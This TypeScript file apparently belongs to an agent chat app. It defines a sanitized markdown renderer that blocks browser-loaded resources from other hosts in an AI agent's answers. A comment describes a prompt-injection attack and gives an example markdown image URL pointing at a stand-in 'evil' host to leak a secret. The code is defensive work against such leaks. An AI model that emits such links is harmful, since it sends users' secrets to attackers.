import { inject, Injectable } from '@angular/core'
import { DomSanitizer, SafeHtml } from '@angular/platform-browser'
import DOMPurify from 'dompurify'
import { Marked, Renderer, TokenizerExtension } from 'marked'
import { COPY_FEEDBACK_MS, copyText } from './clipboard.utils'
import { CASE_REFERENCE_SOURCE, caseLink, caseReference, parseCaseReference } from './case-reference.utils'

const CODE_CLASS = 'ds-md-code'
const COPY_BUTTON_CLASS = 'ds-md-code__copy'

/** Marker set on an element whose external resource was removed (styled by `[data-blocked]` in the design system). */
export const BLOCKED_RESOURCE_MARKER = 'external-resource'

/** Attributes the browser fetches on its own, without a click: the exfiltration channel of a rendered answer. */
const AUTO_LOADED_ATTRIBUTES = ['src', 'poster', 'background', 'xlink:href'] as const

/**
 * Tags that load (or can load) a resource without a click, or carry CSS that can (`<style>`, SVG), or post data away
 * (`<form>`). None of them is needed to read an agent's answer.
 */
const FORBIDDEN_TAGS = [
  'video',
  'audio',
  'source',
  'picture',
  'track',
  'iframe',
  'object',
  'embed',
  'form',
  'link',
  'meta',
  'base',
  'style',
  'svg',
  'math',
]

/**
 * True when the browser may load `value` without a click: same origin as Coday, or embedded (`data:image/...`,
 * `blob:`). Anything else (another host, a protocol-relative `//host`, an unparsable value) is refused.
 */
export function isSafeResource(value: string): boolean {
  const url = value.trim()
  if (/^data:image\//i.test(url) || /^blob:/i.test(url)) return true
  try {
    return new URL(url, window.location.href).origin === window.location.origin
  } catch {
    return false
  }
}

/**
 * Dedicated DOMPurify instance: the hook below must not leak to the other callers of the global DOMPurify.
 *
 * Rule: an answer is written by an agent that may have read a prompt injection, so nothing in it may make the
 * browser contact another host without a click (`![x](https://evil/?d=<secret>)` is enough to leak data). Links
 * stay: following one is a decision of the user.
 */
const purifier = DOMPurify(window)
purifier.addHook('afterSanitizeAttributes', (node) => {
  if (node.nodeType !== Node.ELEMENT_NODE) return
  const element = node as Element
  // Several URLs in one attribute, of no use in a chat: always removed.
  element.removeAttribute('srcset')
  let blocked = false
  for (const attribute of AUTO_LOADED_ATTRIBUTES) {
    const value = element.getAttribute(attribute)
    if (value !== null && !isSafeResource(value)) {
      element.removeAttribute(attribute)
      blocked = true
    }
  }
  if (blocked) {
    element.setAttribute('data-blocked', BLOCKED_RESOURCE_MARKER)
    if (element.tagName === 'IMG') {
      element.setAttribute('title', 'External image blocked')
      // The alt text is what the user sees in place of the image: never leave it empty.
      if (!element.getAttribute('alt')) element.setAttribute('alt', 'External image blocked')
    }
  }
})

/** Class of the anchor of a case reference, and the attributes the labelling directive reads. */
export const CASE_REF_CLASS = 'agentos-case-ref'
export const CASE_REF_ATTRIBUTE = 'data-case-ref'
export const CASE_REF_LABEL_ATTRIBUTE = 'data-case-label'

/** The placeholder label of a case whose title is not (or not yet) known: `Case <first 8 characters>`. */
export function caseRefPlaceholder(caseId: string): string {
  return `Case ${caseId.slice(0, 8)}`
}

/**
 * Inline extension: a bare `agentos://case/<uuid>` in a text is a link token, which `renderer.link` then renders as the
 * anchor of a case reference. Going through marked leaves code spans and fenced blocks alone by construction, and a
 * reference that is not exactly a UUID (an extra path, a non-UUID) is not tokenized, so it stays text.
 */
const caseReferenceExtension: TokenizerExtension = {
  name: 'agentosCaseReference',
  level: 'inline',
  start: (src: string) => src.search(/agentos:\/\//i),
  tokenizer(src: string) {
    if (this.lexer.state.inLink) return undefined
    const match = new RegExp(`^${CASE_REFERENCE_SOURCE}(?![\\w/-])`, 'i').exec(src)
    if (!match) return undefined
    const raw = match[0]
    return {
      type: 'link',
      raw,
      href: raw,
      title: null,
      text: raw,
      tokens: [{ type: 'text', raw, text: raw, escaped: true }],
    }
  },
}

// A dedicated instance: the extension must not leak into the global `marked` that other code may use.
const markdown = new Marked({ extensions: [caseReferenceExtension] })

export interface MarkdownRenderOptions {
  /** Offer a copy button on fenced code blocks (default true). */
  copyButton?: boolean
}

function isExternal(href: string): boolean {
  if (!href || href.startsWith('/') || href.startsWith('#') || href.startsWith('?')) return false
  try {
    return new URL(href, window.location.href).hostname !== window.location.hostname
  } catch {
    return href.startsWith('//')
  }
}

function buildRenderer(copyButton: boolean): Renderer {
  const renderer = new Renderer()
  const link = renderer.link.bind(renderer)
  const code = renderer.code.bind(renderer)
  const table = renderer.table.bind(renderer)
  renderer.code = (token): string =>
    `<div class="${CODE_CLASS}">` +
    code(token).replace('<pre>', '<pre class="agentos-chat-code-block">') +
    (copyButton
      ? `<button type="button" aria-label="Copy code" class="${COPY_BUTTON_CLASS}">` +
        '<span class="material-icons" aria-hidden="true">content_copy</span></button>'
      : '') +
    '</div>'
  // The wrapper scrolls a wide table sideways instead of squeezing its columns or clipping it (styled by .ds-md-table).
  renderer.table = (token): string => `<div class="ds-md-table">${table(token)}</div>`
  renderer.link = (token): string => {
    const caseId = parseCaseReference(token.href)
    if (caseId) {
      // A bare reference (its label is the reference itself) is labelled by the directive with the title the reader may
      // see; a markdown link keeps the label its author wrote, and only gets the title as a tooltip.
      const auto = parseCaseReference(token.text) === caseId || !token.text.trim()
      const label = auto ? caseRefPlaceholder(caseId) : renderer.parser.parseInline(token.tokens ?? [])
      return (
        `<a href="${caseLink(caseId)}" class="${CASE_REF_CLASS}" ${CASE_REF_ATTRIBUTE}="${caseId}" ` +
        `${CASE_REF_LABEL_ATTRIBUTE}="${auto ? 'auto' : 'own'}" title="${caseReference(caseId)}">${label}</a>`
      )
    }
    let html = link(token)
    if (isExternal(token.href))
      html = html
        .replace('<a ', '<a target="_blank" rel="noopener noreferrer" ')
        .replace('</a>', '<span class="external-link-icon" aria-hidden="true">↗</span></a>')
    return html
  }
  return renderer
}

// Two fixed renderers keep rendering stateless.
const renderers = { withCopy: buildRenderer(true), withoutCopy: buildRenderer(false) }

function onCopyClick(event: Event): void {
  const button = (event.target as Element | null)?.closest?.<HTMLElement>(`.${COPY_BUTTON_CLASS}`)
  if (!button) return
  const code = button.closest(`.${CODE_CLASS}`)?.querySelector('pre')?.textContent
  if (code == null) return
  // marked appends a newline that is not part of the code.
  void copyText(code.replace(/\n$/, '')).then((ok) => {
    const icon = button.querySelector('.material-icons')
    if (!ok || !icon) return
    icon.textContent = 'check'
    setTimeout(() => (icon.textContent = 'content_copy'), COPY_FEEDBACK_MS)
  })
}

let copyListenerInstalled = false

/**
 * Delegated listener: streaming replaces the innerHTML, so the button cannot hold its own listener.
 * Installed once, lazily, so it also works for callers of `renderSanitizedMarkdown` that never inject the service.
 */
function ensureCopyListener(): void {
  if (copyListenerInstalled || typeof document === 'undefined') return
  copyListenerInstalled = true
  document.addEventListener('click', onCopyClick)
}

/**
 * THE sanitized Markdown pipeline (marked, then DOMPurify) as an HTML string, shared by the chat messages, the
 * delegation outcomes, the editor of the exchange viewer (which needs the markup itself, not a trusted value) and
 * the `agentosMarkdown` pipe (tool descriptions, skill bodies). No resource is loaded from another host: see `purifier`.
 */
export function renderSanitizedMarkdown(text: string, { copyButton = true }: MarkdownRenderOptions = {}): string {
  if (!text) return ''
  if (copyButton) ensureCopyListener()
  const renderer = copyButton ? renderers.withCopy : renderers.withoutCopy
  const html = markdown.parse(text, { renderer, breaks: true, gfm: true, async: false }) as string
  return purifier.sanitize(html, {
    ADD_TAGS: ['span'],
    ADD_ATTR: ['aria-hidden', 'aria-label', 'target', 'rel', CASE_REF_ATTRIBUTE, CASE_REF_LABEL_ATTRIBUTE],
    // `style` would let `background:url(...)` through; marked aligns table columns with `align`, not `style`.
    FORBID_ATTR: ['style'],
    FORBID_TAGS: FORBIDDEN_TAGS,
    ALLOWED_URI_REGEXP: /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp):|[^a-z]|[a-z+.-]+(?:[^a-z+.-:]|$))/i,
  })
}

/** Single sanitized Markdown pipeline shared by chat messages and delegation outcomes. */
@Injectable({ providedIn: 'root' })
export class MarkdownRendererService {
  private readonly sanitizer = inject(DomSanitizer)

  render(text: string, options: MarkdownRenderOptions = {}): SafeHtml {
    if (!text) return ''
    return this.sanitizer.bypassSecurityTrustHtml(renderSanitizedMarkdown(text, options))
  }
}
